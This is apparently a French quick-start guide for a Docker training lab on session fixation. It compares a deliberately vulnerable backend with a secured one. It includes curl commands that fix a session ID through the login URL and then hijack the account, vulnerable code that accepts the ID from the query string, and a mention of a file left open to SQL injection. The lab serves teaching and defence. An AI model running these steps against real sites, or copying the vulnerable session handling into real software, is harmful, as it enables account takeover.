# Démarrage Rapide : Session Fixation

## 🚀 Commençons!

### Étape 1 : Démarrer le Projet

```bash
# Depuis le répertoire racine
docker compose up -d --build

# Vérifier que les services tournent
docker compose ps

# Attendus: 
# - blog-backend-vulnerable:5001
# - blog-backend-secure:5000
```

### Étape 2 : Exécuter les Tests

#### Option A : Test Python Automatique (Recommandé)

```bash
# Le script teste tout automatiquement
python3 test_session_fixation.py
```

**Résultats attendus:**
- ✅ Attaque réussit sur le port 5001 (vulnérable)
- ✅ Attaque bloquée sur le port 5000 (sécurisé)

#### Option B : Tests Bash Interactifs

```bash
# Menu interactif
bash test_session_fixation.sh

# Ou lancer directement
bash test_session_fixation.sh --all
```

#### Option C : Tests Manuels avec cURL

```bash
# Générer un sessionId
SESSION_ID="attack_$(date +%s)"

# Attaquer le serveur vulnérable
curl -X POST "http://localhost:5001/api/auth/login?sessionId=${SESSION_ID}" \
  -H "Content-Type: application/json" \
  -d '{"username":"testuser","password":"password123"}' \
  -c cookies.txt

# Hijacker la session
curl http://localhost:5001/api/auth/me \
  -H "Cookie: sessionId=${SESSION_ID}"

# Réponse: ✓ Vous avez accès au compte (attaque réussie!)
```

---

## 🎯 Les 5 Étapes de l'Attaque

### 1️⃣ Attaquant choisit un sessionId

```bash
SESSION_ID="attack123"
```

### 2️⃣ Attaquant crée un lien malveillant

```
http://localhost:5001/api/auth/login?sessionId=attack123
```

### 3️⃣ Victime clique et se connecte

```bash
curl -X POST "http://localhost:5001/api/auth/login?sessionId=attack123" \
  -H "Content-Type: application/json" \
  -d '{"username":"testuser","password":"password123"}'
```

### 4️⃣ Serveur accepte le même sessionId

```json
{
  "user": { "username": "testuser", ... },
  "sessionId": "attack123"  // ❌ Pas régénéré!
}
```

### 5️⃣ Attaquant hijacke avec le même ID

```bash
curl http://localhost:5001/api/auth/me \
  -H "Cookie: sessionId=attack123"

# Réponse: Accès obtenu! ❌
```

---

## 📊 Résumé des Tests

| Test | Vulnérable (5001) | Sécurisé (5000) |
|------|-------------------|-----------------|
| SessionId accepté de l'URL | ✅ Oui | ❌ Non |
| SessionId régénéré après login | ❌ Non | ✅ Oui |
| Attaque réussit | ✅ Oui | ❌ Non |
| HttpOnly flag | ❌ Non | ✅ Oui |
| CSRF token | ❌ Non | ✅ Oui |

---

## 🔍 Explorer le Code

### Fichiers Vulnérables

```
backend/
├── server.js                      # Port 5000 (sécurisé)
├── server_vulnerable.js           # Port 5001 (vulnérable)
├── routes/
│   ├── auth.js                   # Sécurisé
│   ├── auth_vulnerable.js        # Vulnérable (SQL Injection)
│   └── auth-secure.js            # Avec JWT
└── middleware/
    ├── session-secure.js         # Sécurisé
    └── auth.js                   # Authentification
```

### Code Vulnérable

```javascript
// ❌ VULNÉRABLE: Accepte sessionId de l'URL
let sessionId = req.query.sessionId || req.cookies.sessionId;

// ❌ Pas de régénération après login
function vulnerableLogin(req, res, user) {
  const sessionId = req.sessionId;  // MÊME ID
  setVulnerableSession(sessionId, user);
}
```

### Code Sécurisé

```javascript
// ✅ SÉCURISÉ: Génère toujours côté serveur
const sessionId = generateSessionId();

// ✅ Régénère après login
function secureLogin(req, res, user, oldSessionId) {
  regenerateSecureSession(req, res, oldSessionId);  // Nouvelle session
  setSecureSession(newSessionId, user);
}
```

---

## 📚 Fichiers de Documentation

| Fichier | Description |
|---------|-------------|
| `SESSION_FIXATION_ATTACK_GUIDE.md` | Guide complet détaillé |
| `COMPARISON_GUIDE.md` | Comparaison vulnérable vs sécurisé |
| `SESSION_FIXATION_LAB_README.md` | Documentation du lab |
| `VULNERABILITY_GUIDE_FIXATION_SECURE.md` | Mesures de sécurité |

---

## 🧪 Exercices Pratiques

### Exercice 1 : Modifier l'Attaque
Changez le sessionId plusieurs fois. Comment le serveur réagit?

### Exercice 2 : Tester la Régénération
Comparez le sessionId avant et après login sur les deux serveurs.

### Exercice 3 : Analyser les Cookies
```bash
# Voir les flags de sécurité des cookies
curl -i http://localhost:5001/api/auth/login -X POST \
  -H "Content-Type: application/json" \
  -d '{"username":"testuser","password":"password123"}' \
  | grep -i "set-cookie"

# Comparez avec le port 5000
```

### Exercice 4 : Implémenter le Fix
Modifiez le code vulnérable pour régénérer le sessionId après login.

---

## ⚡ Commandes Rapides

```bash
# Tous les tests
python3 test_session_fixation.py

# Tester uniquement le serveur vulnérable
bash test_session_fixation.sh --vulnerable

# Tester uniquement le serveur sécurisé
bash test_session_fixation.sh --secure

# Comparer les deux
bash test_session_fixation.sh --all

# Vérifier la régénération
bash test_session_fixation.sh --regeneration

# Réinitialiser les services
docker compose down -v
docker compose up -d --build

# Voir les logs
docker compose logs -f blog-backend-vulnerable
docker compose logs -f blog-backend-secure
```

---

## 🎓 Ce que vous Allez Apprendre

✅ Comment fonctionne l'attaque de session fixation
✅ Pourquoi accepter les sessionIds de l'utilisateur est dangereux
✅ L'importance de la régénération des sessions
✅ Les flags de sécurité des cookies (HttpOnly, Secure, SameSite)
✅ La différence entre code vulnérable et sécurisé
✅ Comment tester les vulnérabilités de session

---

## 🚨 Points Importants

**🔴 Vulnérable:**
- SessionId accepté de l'URL
- SessionId non régénéré
- Pas de HttpOnly flag
- Pas de CSRF token
- Attaque fonctionne

**🟢 Sécurisé:**
- SessionId généré côté serveur
- SessionId régénéré après login
- HttpOnly + Secure flags
- CSRF token présent
- Session binding (IP+User-Agent)

---

## 📖 Pour Approfondir

- Lire `SESSION_FIXATION_ATTACK_GUIDE.md` pour plus de détails
- Lire `COMPARISON_GUIDE.md` pour le code côte à côte
- Consulter les [ressources OWASP](https://owasp.org/www-community/attacks/Session_fixation)
- Consulter [CWE-384](https://cwe.mitre.org/data/definitions/384.html)

---

## ✅ Vérification

Après les tests, vous devriez voir:

```
✓ Serveur vulnérable accessible
✓ Serveur sécurisé accessible
✓ Attaque réussit sur le port 5001
✓ Attaque bloquée sur le port 5000
```

**C'est tout! Vous avez maintenant testé une attaque de session fixation réelle! 🎉**
